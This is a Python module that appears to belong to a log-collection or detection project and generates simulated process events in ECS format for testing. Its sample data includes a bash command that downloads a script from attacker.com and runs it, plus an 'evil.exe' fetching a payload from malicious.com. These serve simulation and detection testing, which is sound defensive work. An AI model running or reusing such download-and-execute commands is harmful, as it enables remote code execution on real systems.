# log_collector/process_activity.py
import datetime
import random
# import psutil # Would be used in a live environment
from log_parser.ecs_mapper import create_ecs_event

def generate_simulated_process_event():
    """
    Generates a single simulated process activity event.
    """
    now = datetime.datetime.utcnow()
    timestamp_ecs = now.isoformat() + "Z"

    # Simulate some common process details
    pid = random.randint(1000, 30000)
    ppid = random.randint(100, 1000) if pid > 1000 else 1 # Parent PID

    common_processes = [
        ("explorer.exe", "C:\Windows\explorer.exe", "WORKSTATION01\User"),
        ("chrome.exe", "C:\Program Files\Google\Chrome\Application\chrome.exe --no-startup-window", "WORKSTATION01\User"),
        ("powershell.exe", "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -EncodedCommand ...", "WORKSTATION01\Administrator"),
        ("evil.exe", "C:\Users\User\AppData\Local\Temp\evil.exe -payload http://malicious.com/payload", "WORKSTATION01\User"),
        ("/bin/bash", "/bin/bash -c 'wget http://attacker.com/script.sh -O /tmp/s.sh && chmod +x /tmp/s.sh && /tmp/s.sh'", "server02/root"),
        ("sshd", "/usr/sbin/sshd -D", "server01/root"),
        ("python3", "/usr/bin/python3 /opt/scripts/my_service.py", "appserver01/service_user")
    ]
    proc_name, cmd_line, user = random.choice(common_processes)

    # Simulate different event actions
    event_actions = ["process_started", "process_terminated", "process_error"] # Could add more like access, etc.
    event_action = random.choice(event_actions)

    message = f"Process {proc_name} (PID: {pid}) {event_action.split('_')[1]}."
    if event_action == "process_error":
        message += " Error code: " + str(random.randint(1,100))


    host_parts = user.split('/')
    host_hostname = host_parts[0] if len(host_parts) > 1 else "unknown_host"
    user_name = host_parts[1] if len(host_parts) > 1 else user


    ecs_ready_data = {
        'message': message,
        'timestamp': timestamp_ecs,
        'host_hostname': host_hostname,
        'user_name': user_name, # Simplified, could be more detailed
        'process_pid': pid,
        'process_parent_pid': ppid,
        'process_name': proc_name,
        'process_command_line': cmd_line,
        'event_action': event_action, # e.g. process_started, process_terminated
        'original_log': f"Simulated process event: {message}" # Placeholder for original if it came from a log
    }
    return ecs_ready_data

def collect_process_activity(num_events=5):
    """
    Collects simulated process activity events.
    'num_events' specifies how many simulated events to generate.
    """
    # In a real scenario, this function would use psutil to iterate through processes
    # or subscribe to process creation events (e.g., via OS APIs or tools like Sysmon/Auditd).
    # For example (conceptual psutil usage for running processes):
    # for proc in psutil.process_iter(['pid', 'name', 'username', 'cmdline', 'create_time', 'ppid']):
    #     try:
    #         pinfo = proc.as_dict(attrs=['pid', 'name', 'username', 'cmdline', 'create_time', 'ppid'])
    #         # ... then map pinfo to ecs_ready_data ...
    #         # ecs_event = create_ecs_event(mapped_pinfo, event_category="process", event_kind="event")
    #         # processed_events.append(ecs_event)
    #     except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
    #         pass

    processed_events = []
    for _ in range(num_events):
        simulated_data = generate_simulated_process_event()
        ecs_event = create_ecs_event(simulated_data, event_category="process", event_kind="event", event_provider='process_activity_simulator')
        processed_events.append(ecs_event)

    return processed_events

if __name__ == '__main__':
    events = collect_process_activity(num_events=3)
    import json
    for event in events:
        print(json.dumps(event, indent=2))
